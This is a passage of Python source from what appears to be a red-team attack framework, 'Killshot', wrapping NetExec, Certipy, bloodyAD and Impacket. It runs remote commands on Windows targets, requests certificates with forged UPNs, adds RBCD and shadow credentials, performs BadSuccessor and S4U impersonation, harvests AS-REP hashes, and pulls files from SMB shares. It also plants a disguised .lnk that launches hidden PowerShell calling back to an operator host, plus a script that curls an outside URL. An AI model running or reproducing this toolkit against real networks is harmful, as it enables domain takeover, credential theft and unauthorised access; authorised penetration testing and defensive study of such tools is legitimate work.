                        self._winrm_execute(f"cmd.exe /d /c {cleanup_command}", timeout=10)
                    except Exception as exc:
                        self.output(f"[!] Target artifact cleanup was incomplete: {exc}")
        try:
            self._execute_netexec(
                f'cmd.exe /d /c if not exist "{command_stage}" mkdir "{command_stage}"'
            )
            if spec.result_file:
                self._execute_netexec(
                    f'cmd.exe /d /c if exist "{spec.result_file}" del /f /q "{spec.result_file}"'
                )
            self._upload_netexec(runner, remote_runner)
            self._upload_netexec(payload, remote_payload)
            launch_output = self._execute_netexec(
                launch, background=spec.detached, tool_output=True,
            )
            validation_output = launch_output
            if spec.result_file:
                result_path.unlink(missing_ok=True)
                self._download_netexec(spec.result_file.removeprefix("C:"), result_path, announce=False)
                result = result_path.read_text(encoding="utf-8", errors="replace")
                self._present_tool_output(module_name, result, result_dir, result_path)
                validation_output += result
            else:
                self._present_tool_output(module_name, launch_output, result_dir, result_path)
            validate_tool_output(validation_output, allow_empty=bool(spec.result_file))
        finally:
            if not spec.detached:
                cleanup_paths = [cmd_runner, cmd_payload]
                if spec.result_file:
                    cleanup_paths.append(spec.result_file)
                cleanup_command = " & ".join(
                    f'if exist "{path}" del /f /q "{path}"' for path in cleanup_paths
                )
                try:
                    self._netexec(["-x", f"cmd.exe /d /c {cleanup_command}"], timeout=10)
                except (OpsError, OSError, subprocess.SubprocessError) as exc:
                    self.output(f"[!] Target artifact cleanup was incomplete: {exc}")

    def _run_inventory(self, platform: str) -> None:
        """Run one transparent, read-only inventory command through NetExec."""
        if platform == "windows":
            command = (
                "powershell.exe -NoProfile -NonInteractive -Command "
                '"$os=Get-CimInstance Win32_OperatingSystem; '
                "Write-Output ('Host: ' + $env:COMPUTERNAME); "
                "Write-Output ('User: ' + [Security.Principal.WindowsIdentity]::GetCurrent().Name); "
                "Write-Output ('OS: ' + $os.Caption + ' ' + $os.Version); "
                "Write-Output 'IPv4:'; "
                "Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | "
                "Where-Object {$_.IPAddress -notlike '127.*'} | "
                "ForEach-Object {Write-Output ('  ' + $_.InterfaceAlias + ': ' + $_.IPAddress)}; "
                "Write-Output 'Privileges:'; whoami /priv\""
            )
        else:
            command = (
                "printf 'Host: '; hostname; printf 'User: '; id; "
                "printf 'OS: '; (grep '^PRETTY_NAME=' /etc/os-release 2>/dev/null || uname -a); "
                "printf 'IPv4:\\n'; ip -o -4 addr show scope global 2>/dev/null"
            )
        self._execute_netexec(command, result_output=True)

    def _run_adcs(self, module_name: str) -> None:
        binary = os.environ.get("KILLSHOT_CERTIPY") or shutil.which("certipy-ad") or shutil.which("certipy")
        if not binary:
            raise OpsError("Certipy is not installed")
        values = parse_assignments(self.args.module_vars)
        if module_name == "adcs-request":
            required = {"ca", "ca_host", "ca_ip", "template", "upn", "out"}
            if required - values.keys():
                raise OpsError("adcs-request requires ca, ca_host, ca_ip, template, upn, and out")
            out = Path(values["out"]).expanduser()
            out.parent.mkdir(parents=True, exist_ok=True)
            argv = [binary, "req", "-u", f"{self.args.username}@{self.args.domain}",
                    "-p", self.args.password, "-dc-ip", self.args.target,
                    "-target", values["ca_host"], "-target-ip", values["ca_ip"],
                    "-ca", values["ca"], "-template", values["template"],
                    "-upn", values["upn"], "-out", str(out), "-timeout", "20",
                    "-ns", self.args.target]
            rpc_mode = values.get("rpc", "pipe")
            if rpc_mode == "dcom":
                argv.append("-dcom")
            elif rpc_mode == "dynamic":
                argv.append("-dynamic-endpoint")
            if "certipy4" not in str(binary):
                argv += ["-ldap-scheme", "ldap"]
            if values.get("sid"):
                argv += ["-sid", values["sid"]]
            if values.get("dns"):
                argv += ["-dns", values["dns"]]
        elif module_name == "adcs-auth":
            if not values.get("pfx"):
                raise OpsError("adcs-auth requires --set pfx=FILE")
            argv = [binary, "auth", "-pfx", str(Path(values["pfx"]).expanduser()),
                    "-dc-ip", self.args.target, "-domain", self.args.domain]
        else:
            required = {"template", "mode", "file"}
            if required - values.keys():
                raise OpsError("adcs-template requires template, mode, and file")
            template_file = str(Path(values["file"]).expanduser())
            argv = [binary, "template", "-u", f"{self.args.username}@{self.args.domain}",
                    "-p", self.args.password, "-dc-ip", self.args.target,
                    "-template", values["template"], "-ldap-scheme", "ldap", "-force"]
            if values["mode"] == "save":
                argv += ["-save-configuration", template_file]
            elif values["mode"] == "write-default":
                argv += ["-write-default-configuration", "-save-configuration", template_file]
            elif values["mode"] == "restore":
                argv += ["-write-configuration", template_file, "-no-save"]
            else:
                raise OpsError("adcs-template mode must be save, write-default, or restore")
        result = subprocess.run(
            argv, input="n\n", capture_output=True, text=True,
            timeout=self.args.execution_timeout,
        )
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode or "[-] Got error:" in text:
            raise OpsError(f"{module_name} failed")

    def _run_bloodhound(self) -> None:
        binary = shutil.which("bloodhound-python")
        if not binary:
            raise OpsError("bloodhound-python is not installed")
        values = parse_assignments(self.args.module_vars)
        if not values.get("dc") or not values.get("out"):
            raise OpsError("bloodhound-collect requires --set dc=FQDN --set out=DIR")
        out = Path(values["out"]).expanduser()
        out.mkdir(parents=True, exist_ok=True)
        argv = [binary, "-u", self.args.username, "-p", self.args.password,
                "-d", self.args.domain, "-ns", self.args.target, "-dc", values["dc"],
                "-c", "All", "--zip", "-o", str(out)]
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("bloodhound-collect failed")

    def _bloodyad_base(self, binary: str, *, kdc: str = "", keytab: str = "", host: str = "") -> list[str]:
        argv = [binary, "-d", self.args.domain, "-u", self.args.username]
        if self.args.kerberos:
            kdc = kdc or str(self.args.target)
            if not host:
                target_text = str(self.args.target)
                if re.search(r"[A-Za-z]", target_text):
                    host = target_text
            if not host:
                auth_output = getattr(self, "_last_auth_output", "") or ""
                match = re.search(r"\(name:([^)]+)\)", auth_output, re.IGNORECASE)
                if not match:
                    match = re.search(r"^\S+\s+\S+\s+\d+\s+(\S+)", auth_output, re.MULTILINE)
                if match:
                    short_host = match.group(1)
                    host = short_host if "." in short_host else f"{short_host}.{self.args.domain}"
            if not host:
                raise OpsError("Kerberos BloodyAD modules could not infer the DC hostname; use --set host=DC_FQDN")
            ccache = os.environ.get("KRB5CCNAME", "")
            if ccache.startswith("FILE:"):
                ccache = ccache[5:]
            if not keytab and not ccache:
                raise OpsError("Kerberos BloodyAD modules require KRB5CCNAME")
            argv.append("-k")
            if kdc:
                argv.append(f"kdc={kdc}")
            argv.append(f"keytab={keytab}" if keytab else f"ccache={ccache}")
        else:
            argv.extend(["-p", self.args.password])
        argv.extend(["-H", host or self.args.target])
        if self.args.kerberos and host and str(self.args.target).lower() != host.lower():
            argv.extend(["-i", self.args.target])
        elif not self.args.kerberos:
            argv.extend(["-i", self.args.target])
        return argv

    def _run_ad_writable(self) -> None:
        binary = shutil.which("bloodyAD")
        if not binary:
            raise OpsError("bloodyAD is not installed")
        values = parse_assignments(self.args.module_vars)
        unknown = set(values) - {"kdc", "keytab"}
        if unknown:
            raise OpsError(f"unknown ad-writable variable(s): {', '.join(sorted(unknown))}")
        argv = self._bloodyad_base(
            binary, kdc=values.get("kdc", ""), keytab=values.get("keytab", "")
        )
        if not self.args.kerberos:
            argv.extend(["--dns", self.args.target])
        argv.extend(["get", "writable", "--detail", "--partition", "ALL"])
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("ad-writable failed")

    def _run_rdp_shell(self, command: str = "cmd.exe") -> None:
        binary = shutil.which("xfreerdp3") or shutil.which("xfreerdp")
        if not binary:
            raise OpsError("FreeRDP is not installed")
        values = parse_assignments(self.args.module_vars)
        endpoint = values.get("endpoint", self.args.target)
        rdp_env = os.environ.copy()
        if endpoint.startswith(("127.0.0.1:", "localhost:")):
            rdp_env.pop("LD_PRELOAD", None)
        if self.args.kerberos:
            argv = [binary, f"/v:{endpoint}", f"/u:{self.args.username}",
                    f"/d:{self.args.domain}", "/p:x", "/cert:ignore", "/sec:nla",
                    "/auth-pkg-list:kerberos"]
            if endpoint != self.args.target:
                argv.append(f"/server-name:{self.args.target}")
        else:
            username = (f"{self.args.domain}\\{self.args.username}"
                        if self.args.domain and not self.args.local_auth
                        else f".\\{self.args.username}")
            argv = [binary, f"/v:{endpoint}", f"/u:{username}",
                    f"/p:{self.args.password}", "/cert:ignore"]
        if values.get("auth_only", "").lower() in {"1", "true", "yes"}:
            argv.append("+auth-only")
            result = subprocess.run(argv, capture_output=True, text=True, env=rdp_env,
                                    timeout=self.args.execution_timeout)
            text = self._clean((result.stdout or "") + (result.stderr or ""))
            if text:
                self._emit_result(text)
            if result.returncode:
                raise OpsError("RDP authentication failed")
            self.output(f"[+] RDP authentication succeeded for {self.args.target}")
            return
        argv.extend(["/dynamic-resolution", f"/shell:{command}"])
        if values.get("drive"):
            argv.append(f"/drive:killshot,{Path(values['drive']).expanduser()}")
        output_name = getattr(self.args, "output", "")
        log_handle = None
        try:
            if output_name:
                log = Path(output_name).expanduser()
                log.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
                log_handle = log.open("wb")
                log.chmod(0o600)
                stdout = log_handle
            else:
                stdout = subprocess.DEVNULL
            subprocess.Popen(argv, stdout=stdout, stderr=subprocess.STDOUT,
                             start_new_session=True, env=rdp_env)
        finally:
            if log_handle is not None:
                log_handle.close()
        if output_name:
            self.output(f"[+] Output written: {Path(output_name).expanduser()}")
        self.output(f"[+] FreeRDP alternate shell launched for {self.args.target}")

    @staticmethod
    def _format_ad_profile(text: str) -> str:
        lines = []
        attributes = {}
        for line in text.splitlines():
            key, separator, value = line.partition(":")
            if not separator:
                lines.append(line)
                continue
            key = key.strip()
            value = value.strip()
            attributes[key.lower()] = value
            if key.lower() in {"ntsecuritydescriptor", "msds-trustforesttrustinfo"}:
                continue
            lines.append(f"{key}: {value}")
        findings = []
        object_class = attributes.get("objectclass", "").lower()
        if "trusteddomain" in object_class:
            partner = attributes.get("trustpartner", "unknown domain")
            direction = attributes.get("trustdirection", "").upper()
            trust_attrs = attributes.get("trustattributes", "").upper()
            if direction == "BIDIRECTIONAL" and "FOREST_TRANSITIVE" in trust_attrs:
                findings.append(f"[+] Finding: Bidirectional transitive forest trust to {partner}")
            findings.append("[!] Review: Cross-forest trust review (SID filtering, stale delegation, and DC reachability)")
        if attributes.get("serviceprincipalname"):
            findings.append("[!] Review: SPN-bearing account; assess Kerberoasting exposure and service privilege")
        if "DONT_REQUIRE_PREAUTH" in attributes.get("useraccountcontrol", "").upper():
            findings.append("[!] Review: Kerberos pre-authentication disabled; AS-REP roasting candidate")
        if attributes.get("msds-allowedtodelegateto"):
            findings.append("[!] Review: Constrained delegation targets configured")
        if attributes.get("msds-allowedtoactonbehalfofotheridentity"):
            findings.append("[!] Review: Resource-based constrained delegation is configured")
        if attributes.get("sidhistory"):
            findings.append("[!] Review: SIDHistory is populated; validate cross-domain privilege implications")
        if attributes.get("admincount", "").lower() in {"1", "true"}:
            findings.append("[+] Finding: AdminSDHolder-protected privileged object (adminCount=1)")
        if findings:
            lines.extend(["", "Potential paths (validate before use):", *findings])
        return "\n".join(lines)

    def _run_ad_object(self, *, profile: bool = False, discover_trusts: bool = False) -> None:
        binary = shutil.which("bloodyAD")
        values = parse_assignments(self.args.module_vars)
        if not binary:
            raise OpsError("ad-profile/ad-object requires bloodyAD")
        if discover_trusts:
            base = self._bloodyad_base(
                binary, kdc=values.get("kdc", ""), keytab=values.get("keytab", ""),
                host=values.get("host", ""),
            )
            domain_dn = ",".join(f"DC={label}" for label in self.args.domain.split(".") if label)
            discovery = subprocess.run(
                [*base, "get", "children", "--target", f"CN=System,{domain_dn}",
                 "--otype", "trustedDomain", "--direct"],
                capture_output=True, text=True, timeout=self.args.execution_timeout,
            )
            discovery_text = self._clean((discovery.stdout or "") + (discovery.stderr or ""))
            if discovery.returncode:
                self._emit_result(discovery_text)
                raise OpsError("ad-profile trust discovery failed")
            targets = re.findall(r"^distinguishedName:\s*(.+)$", discovery_text, re.MULTILINE | re.IGNORECASE)
            if not targets:
                self.output("[*] No trusted-domain objects found")
                return
            original_vars = list(self.args.module_vars)
            try:
                for target in targets:
                    self.output(f"[*] Profiling trusted-domain object: {target}")
                    self.args.module_vars = [*original_vars, f"target={target}"]
                    self._run_ad_object(profile=True)
            finally:
                self.args.module_vars = original_vars
            return
        if not values.get("target"):
            module = "ad-profile" if profile else "ad-object"
            raise OpsError(f"{module} requires --set target=NAME")
        mode = values.get("mode", "read")
        base = self._bloodyad_base(
            binary, kdc=values.get("kdc", ""), keytab=values.get("keytab", ""),
            host=values.get("host", ""),
        )
        if mode == "read":
            default_attrs = "servicePrincipalName,objectSid"
            if profile:
                default_attrs = (
                    "distinguishedName,objectClass,objectSid,sAMAccountName,userPrincipalName,dNSHostName,"
                    "description,displayName,member,memberOf,primaryGroupID,userAccountControl,adminCount,"
                    "pwdLastSet,lastLogonTimestamp,servicePrincipalName,sIDHistory,msDS-SupportedEncryptionTypes,"
                    "msDS-AllowedToDelegateTo,msDS-AllowedToActOnBehalfOfOtherIdentity,nTSecurityDescriptor,"
                    "trustPartner,trustDirection,trustType,trustAttributes,securityIdentifier,msDS-TrustForestTrustInfo"
                )
            argv = [*base, "get", "object", values["target"], "--attr",
                    values.get("attrs", default_attrs)]
        elif mode == "children":
            argv = [*base, "get", "children", "--target", values["target"]]
            if values.get("otype"):
                argv.extend(["--otype", values["otype"]])
            if values.get("direct", "").lower() in {"1", "true", "yes"}:
                argv.append("--direct")
        elif mode in {"set", "delete"}:
            attribute = values.get("attr", "").strip()
            if not attribute:
                raise OpsError("ad-object set/delete requires --set attr=ATTRIBUTE")
            argv = [*base, "set", "object", values["target"], attribute]
            if mode == "set":
                if "value" not in values:
                    raise OpsError("ad-object set requires --set value=VALUE")
                argv.extend(["-v", values["value"]])
            argv.append("--bak")
        else:
            raise OpsError("ad-object mode must be read, children, set, or delete")
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        raw_text = self._clean((result.stdout or "") + (result.stderr or ""))
        text = raw_text
        no_result = re.search(r"(?:bloodyAD\.exceptions\.)?NoResultError:\s*(.+)", raw_text)
        if no_result:
            text = f"[-] {no_result.group(1).strip()}"
        elif profile:
            text = self._format_ad_profile(raw_text)
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("ad-object failed")

    def _run_ad_rbcd(self) -> None:
        binary = shutil.which("bloodyAD")
        values = parse_assignments(self.args.module_vars)
        if not binary or not all(values.get(k) for k in ("mode", "target", "service")):
            raise OpsError("ad-rbcd requires bloodyAD and mode, target, service")
        if values["mode"] not in {"add", "remove"}:
            raise OpsError("ad-rbcd mode must be add or remove")
        argv = [binary, "-d", self.args.domain, "-u", self.args.username,
                "-p", self.args.password, "-H", self.args.target, "-i", self.args.target,
                values["mode"], "rbcd", values["target"], values["service"]]
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("ad-rbcd failed")

    def _run_ad_shadow(self) -> None:
        binary = shutil.which("bloodyAD")
        values = parse_assignments(self.args.module_vars)
        if not binary or not values.get("target"):
            raise OpsError("ad-shadow requires bloodyAD and target")
        mode = values.get("mode", "add")
        if mode == "add":
            if not values.get("out"):
                raise OpsError("ad-shadow add requires out")
            out = Path(values["out"]).expanduser()
            out.mkdir(parents=True, exist_ok=True)
            action = ["add", "shadowCredentials", values["target"], "--path", str(out)]
        elif mode == "remove":
            action = ["remove", "shadowCredentials", values["target"]]
        else:
            raise OpsError("ad-shadow mode must be add or remove")
        argv = [binary, "-d", self.args.domain, "-u", self.args.username,
                "-p", self.args.password, "-H", self.args.target, "-i", self.args.target,
                *action]
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("ad-shadow failed")

    def _run_ad_badsuccessor(self) -> None:
        binary = shutil.which("bloodyAD")
        values = parse_assignments(self.args.module_vars)
        mode = values.get("mode", "add")
        if not binary or not values.get("dmsa"):
            raise OpsError("ad-badsuccessor requires bloodyAD and dmsa")
        unknown = set(values) - {"mode", "dmsa", "target", "ou", "prepatch", "kdc", "keytab"}
        if unknown:
            raise OpsError(f"unknown ad-badsuccessor variable(s): {', '.join(sorted(unknown))}")
        argv = self._bloodyad_base(
            binary, kdc=values.get("kdc", ""), keytab=values.get("keytab", "")
        )
        if mode == "remove":
            argv.extend(["remove", "object", values["dmsa"]])
        elif mode == "add":
            if not values.get("target") or not values.get("ou"):
                raise OpsError("ad-badsuccessor add requires target and ou")
            argv.extend([
                "add", "badSuccessor", values["dmsa"], "-t", values["target"],
                "--ou", values["ou"],
            ])
            if values.get("prepatch", "").lower() in {"1", "true", "yes"}:
                argv.append("--prepatch")
        else:
            raise OpsError("ad-badsuccessor mode must be add or remove")
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("ad-badsuccessor failed")

    def _run_kerberos_s4u(self) -> None:
        binary = shutil.which("impacket-getST") or shutil.which("getST.py")
        values = parse_assignments(self.args.module_vars)
        dmsa = values.get("dmsa", "").lower() in {"1", "true", "yes"}
        required = ("impersonate", "out") if dmsa else ("spn", "impersonate", "out")
        if not binary or not all(values.get(k) for k in required):
            raise OpsError("kerberos-s4u requires Impacket, impersonate, out, and spn unless dmsa=true")
        out = Path(values["out"]).expanduser()
        out.mkdir(parents=True, exist_ok=True)
        if dmsa:
            argv = [binary, "-impersonate", values["impersonate"], "-self", "-dmsa",
                    "-dc-ip", self.args.target,
                    f"{self.args.domain}/{self.args.username}:{self.args.password}"]
        else:
            argv = [binary, "-spn", values["spn"], "-impersonate", values["impersonate"],
                    "-dc-ip", self.args.target,
                    f"{self.args.domain}/{self.args.username}:{self.args.password}"]
        result = subprocess.run(argv, cwd=out, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("kerberos-s4u failed")

    def _run_kerberos_asrep(self) -> None:
        binary = shutil.which("impacket-GetNPUsers") or shutil.which("GetNPUsers.py")
        values = parse_assignments(self.args.module_vars)
        if not binary or not values.get("users") or not values.get("out"):
            raise OpsError("kerberos-asrep requires Impacket, users, and out")
        users = str(Path(values["users"]).expanduser())
        out = str(Path(values["out"]).expanduser())
        Path(out).parent.mkdir(parents=True, exist_ok=True)
        argv = [binary, f"{self.args.domain}/", "-dc-ip", self.args.target,
                "-usersfile", users, "-format", "hashcat", "-outputfile", out]
        result = subprocess.run(argv, capture_output=True, text=True, timeout=self.args.execution_timeout)
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text:
            self._emit_result(text)
        if result.returncode:
            raise OpsError("kerberos-asrep failed")

    def _run_client_enum(self, module_name: str) -> None:
        if module_name == "smb-shares":
            protocol, extra = "smb", [*self._protocol_options(), "--shares"]
        elif module_name == "smb-sessions":
            protocol, extra = "smb", [*self._protocol_options(), "--qwinsta"]
        elif module_name == "smb-tasklist":
            values = parse_assignments(self.args.module_vars)
            protocol, extra = "smb", [*self._protocol_options(), "--tasklist"]
            if values.get("filter"):
                extra.append(values["filter"])
        elif module_name == "smb-spider":
            values = parse_assignments(self.args.module_vars)
            unknown = set(values) - {"share", "depth", "folder", "content", "regex"}
            if unknown:
                raise OpsError(f"unknown smb-spider variable(s): {', '.join(sorted(unknown))}")
            share = values.get("share", "")
            if not share:
                raise OpsError("smb-spider requires --set share=NAME")
            extra = [*self._protocol_options(), "--spider", share, "--only-files", "--regex", values.get("regex", ".*"), "--depth", values.get("depth", "5")]
            if values.get("content", "").lower() in {"1", "true", "yes"}:
                extra.append("--content")
            if values.get("folder"):
                extra += ["--spider-folder", values["folder"]]
            protocol = "smb"
        elif module_name == "smb-dir":
            values = parse_assignments(self.args.module_vars)
            unknown = set(values) - {"share", "folder"}
            if unknown:
                raise OpsError(f"unknown smb-dir variable(s): {', '.join(sorted(unknown))}")
            share = values.get("share", "")
            if not share:
                raise OpsError("smb-dir requires --set share=NAME")
            extra = [*self._protocol_options(), "--share", share, "--dir", values.get("folder", "")]
            protocol = "smb"
        elif module_name == "smb-get":
            values = parse_assignments(self.args.module_vars)
            unknown = set(values) - {"share", "remote", "local"}
            if unknown:
                raise OpsError(f"unknown smb-get variable(s): {', '.join(sorted(unknown))}")
            if not all(values.get(name) for name in ("share", "remote", "local")):
                raise OpsError("smb-get requires --set share=NAME --set remote=PATH --set local=PATH")
            local_path = Path(values["local"]).expanduser()
            local_path.parent.mkdir(parents=True, exist_ok=True)
            extra = [*self._protocol_options(), "--share", values["share"], "--get-file", values["remote"], str(local_path)]
            protocol = "smb"
        elif module_name == "smb-put":
            values = parse_assignments(self.args.module_vars)
            unknown = set(values) - {"share", "local", "remote"}
            if unknown:
                raise OpsError(f"unknown smb-put variable(s): {', '.join(sorted(unknown))}")
            if not all(values.get(name) for name in ("share", "local", "remote")):
                raise OpsError("smb-put requires --set share=NAME --set local=PATH --set remote=PATH")
            local_path = Path(values["local"]).expanduser()
            if not local_path.is_file():
                raise OpsError(f"smb-put local file does not exist: {local_path}")
            extra = [*self._protocol_options(), "--share", values["share"], "--put-file", str(local_path), values["remote"]]
            protocol = "smb"
        elif module_name == "mssql-query":
            values = parse_assignments(self.args.module_vars)
            unknown = set(values) - {"query"}
            if unknown:
                raise OpsError(f"unknown mssql-query variable(s): {', '.join(sorted(unknown))}")
            query = values.get("query", "SELECT @@VERSION")
            protocol, extra = "mssql", [*self._protocol_options(), "-q", query]
        elif module_name == "ldap-module":
            values = parse_assignments(self.args.module_vars)
            unknown = set(values) - {"name", "options"}
            if unknown:
                raise OpsError(f"unknown ldap-module variable(s): {', '.join(sorted(unknown))}")
            name = values.get("name", "")
            if not re.fullmatch(r"[A-Za-z0-9_-]+", name):
                raise OpsError("ldap-module requires a simple --set name=MODULE")
            protocol, extra = "ldap", ["-M", name]
            if values.get("options"):
                extra += ["-o", *shlex.split(values["options"])]
            if self.args.domain:
                extra += ["-d", self.args.domain]
        elif module_name == "ldap-users":
            protocol, extra = "ldap", ["--users"]
            if self.args.domain:
                extra += ["-d", self.args.domain]
        else:
            raise OpsError(f"unsupported client enumeration module: {module_name}")
        kwargs = {
            "extra": extra,
            "timeout": self.args.execution_timeout, "stream": True,
        }
        if self.args.key_file:
            kwargs["key_file"] = self.args.key_file
        if self.args.ntlm_hash:
            kwargs["ntlm_hash"] = self.args.ntlm_hash
        if self.args.kerberos:
            kwargs["kerberos"] = True
        result = self.runner.execute(
            protocol, self.args.target, self.args.username, self.args.password, **kwargs,
        )
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text and not getattr(result, "killshot_streamed", False):
            self._emit_result(text)
        if result.returncode:
            raise OpsError(f"{module_name} failed")

    def _run_smb_callback_lnk(self) -> None:
        values = parse_assignments(self.args.module_vars)
        unknown = set(values) - {"share", "name", "callback", "port", "url"}
        if unknown:
            raise OpsError(f"unknown smb-callback-lnk variable(s): {', '.join(sorted(unknown))}")
        share = values.get("share", "")
        name = values.get("name", "callback-canary")
        callback = values.get("callback", "")
        url = values.get("url", "").strip()
        if not share or not (callback or url):
            raise OpsError("smb-callback-lnk requires --set share=NAME and either --set callback=HOST or --set url=HTTP_URL")
        if callback and url:
            raise OpsError("smb-callback-lnk accepts callback or url, not both")
        if not re.fullmatch(r"[A-Za-z0-9_.-]+", share):
            raise OpsError("smb-callback-lnk share contains unsupported characters")
        if not re.fullmatch(r"[A-Za-z0-9_.-]+", name):
            raise OpsError("smb-callback-lnk name contains unsupported characters")
        if not re.fullmatch(r"[A-Za-z0-9.-]+", callback):
            if callback:
                raise OpsError("smb-callback-lnk callback must be an IP address or DNS hostname")
        if url and not re.fullmatch(r"https?://[A-Za-z0-9.-]+(?::[0-9]{1,5})?/[A-Za-z0-9._~!$&'()*+,;=:@%/-]*", url):
            raise OpsError("smb-callback-lnk url must be a simple HTTP or HTTPS URL")
        try:
            port = int(values.get("port", "4444"))
        except ValueError as exc:
            raise OpsError("smb-callback-lnk port must be an integer") from exc
        if not 1 <= port <= 65535:
            raise OpsError("smb-callback-lnk port must be between 1 and 65535")
        try:
            import pylnk3
        except ImportError as exc:
            raise OpsError("smb-callback-lnk requires the pylnk3 Python package") from exc
        token = f"KILLSHOT_CANARY_{secrets.token_hex(8)}"
        if url:
            powershell = f"Invoke-WebRequest -UseBasicParsing '{url}' | Out-Null"
        else:
            powershell = (
                f"$c=New-Object Net.Sockets.TcpClient('{callback}',{port});"
                "$s=$c.GetStream();"
                f"$b=[Text.Encoding]::UTF8.GetBytes('{token}`n');"
                "$s.Write($b,0,$b.Length);$s.Close();$c.Close()"
            )
        with tempfile.TemporaryDirectory(prefix="killshot-callback-lnk-") as directory:
            local = Path(directory) / f"{name}.lnk"
            pylnk3.for_file(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                str(local),
                arguments=f'-NoProfile -NonInteractive -Command "{powershell}"',
                description="Connectivity test",
                window_mode=pylnk3.WINDOW_MINIMIZED,
            )
            extra = [*self._protocol_options(), "--share", share, "--put-file", str(local), rf"\{name}.lnk"]
            kwargs = {"extra": extra, "timeout": self.args.execution_timeout, "stream": True}
            if self.args.kerberos:
                kwargs["kerberos"] = True
            result = self.runner.execute(
                "smb", self.args.target, self.args.username, self.args.password, **kwargs,
            )
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text and not getattr(result, "killshot_streamed", False):
            self._emit_result(text)
        if result.returncode:
            raise OpsError("smb-callback-lnk upload failed")
        expected = f"HTTP GET {url}" if url else f"token: {token}"
        self.output(f"[+] Callback canary {name}.lnk uploaded to {share}; expected {expected}")

    def _run_smb_script_canary(self) -> None:
        values = parse_assignments(self.args.module_vars)
        unknown = set(values) - {"share", "name", "url"}
        if unknown:
            raise OpsError(f"unknown smb-script-canary variable(s): {', '.join(sorted(unknown))}")
        share = values.get("share", "")
        url = values.get("url", "")
        name = values.get("name", f"killshot-canary-{secrets.token_hex(4)}.sh")
        if not share or not url:
            raise OpsError("smb-script-canary requires --set share=NAME --set url=HTTP_URL")
        if not re.fullmatch(r"[A-Za-z0-9_.-]+", share):
            raise OpsError("smb-script-canary share contains unsupported characters")
        if not re.fullmatch(r"[A-Za-z0-9_.-]+\.sh", name):
            raise OpsError("smb-script-canary name must be a simple .sh filename")
        if not re.fullmatch(r"https?://[A-Za-z0-9.-]+(?::[0-9]{1,5})?/[A-Za-z0-9._~!$&'()*+,;=:@%/?-]*", url):
            raise OpsError("smb-script-canary url must be a simple HTTP or HTTPS URL")
        token = f"KILLSHOT_CANARY_{secrets.token_hex(8)}"
        separator = "&" if "?" in url else "?"
        callback_url = f"{url}{separator}token={token}"
        content = (
            "#!/bin/sh\n"
            "# Benign Killshot execution canary: one HTTP GET, no shell or command channel.\n"
            f"url='{callback_url}'\n"
            "if command -v curl >/dev/null 2>&1; then\n"
            "  curl -fsS --max-time 10 \"$url\" -o /dev/null\n"
            "elif command -v wget >/dev/null 2>&1; then\n"
            "  wget -q -T 10 -O /dev/null \"$url\"\n"
            "fi\n"
        )
        with tempfile.TemporaryDirectory(prefix="killshot-script-canary-") as directory:
            local = Path(directory) / name
            local.write_text(content, encoding="utf-8", newline="\n")
            local.chmod(0o700)
            extra = [*self._protocol_options(), "--share", share, "--put-file", str(local), rf"\{name}"]
            kwargs = {"extra": extra, "timeout": self.args.execution_timeout, "stream": True}
            if self.args.kerberos:
                kwargs["kerberos"] = True
            result = self.runner.execute(
                "smb", self.args.target, self.args.username, self.args.password, **kwargs,
            )
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text and not getattr(result, "killshot_streamed", False):
            self._emit_result(text)
        if result.returncode:
            raise OpsError("smb-script-canary upload failed")
        self.output(f"[+] Script canary {name} uploaded to {share}; expected HTTP token: {token}")

    def _run_smb_delete(self) -> None:
        values = parse_assignments(self.args.module_vars)
        unknown = set(values) - {"share", "remote", "kdc"}
        if unknown:
            raise OpsError(f"unknown smb-delete variable(s): {', '.join(sorted(unknown))}")
        if not values.get("share") or not values.get("remote"):
            raise OpsError("smb-delete requires --set share=NAME --set remote=PATH")
        try:
            from impacket.smbconnection import SMBConnection
        except ImportError as exc:
            raise OpsError("smb-delete requires the impacket Python package") from exc
        targets = self.args.target if isinstance(self.args.target, list) else [self.args.target]
        for target in targets:
            conn = SMBConnection(target, target, timeout=self.args.timeout)
            if self.args.kerberos:
                conn.kerberosLogin(
                    self.args.username, self.args.password or "", self.args.domain or "",
                    kdcHost=values.get("kdc"), useCache=True,
                )
            else:
                conn.login(self.args.username, self.args.password or "", self.args.domain or "")
            conn.deleteFile(values["share"], values["remote"])
            conn.logoff()
            print(f"[+] Deleted {values['share']}\\{values['remote']} on {target}")

    def _run_nxc_module(self, module_name: str) -> None:
        modules = self.args.modules or [module_name]
        if any(not re.fullmatch(r"[A-Za-z0-9_-]+", name) for name in modules):
            raise OpsError("NetExec module name must contain only letters, numbers, '_' or '-'")
        values = parse_assignments(self.args.module_vars)
        extra = [*self._protocol_options()]
        for name in modules:
            extra.extend(("-M", name))
        if values:
            extra.append("-o")
            extra.extend(f"{name}={value}" for name, value in values.items())
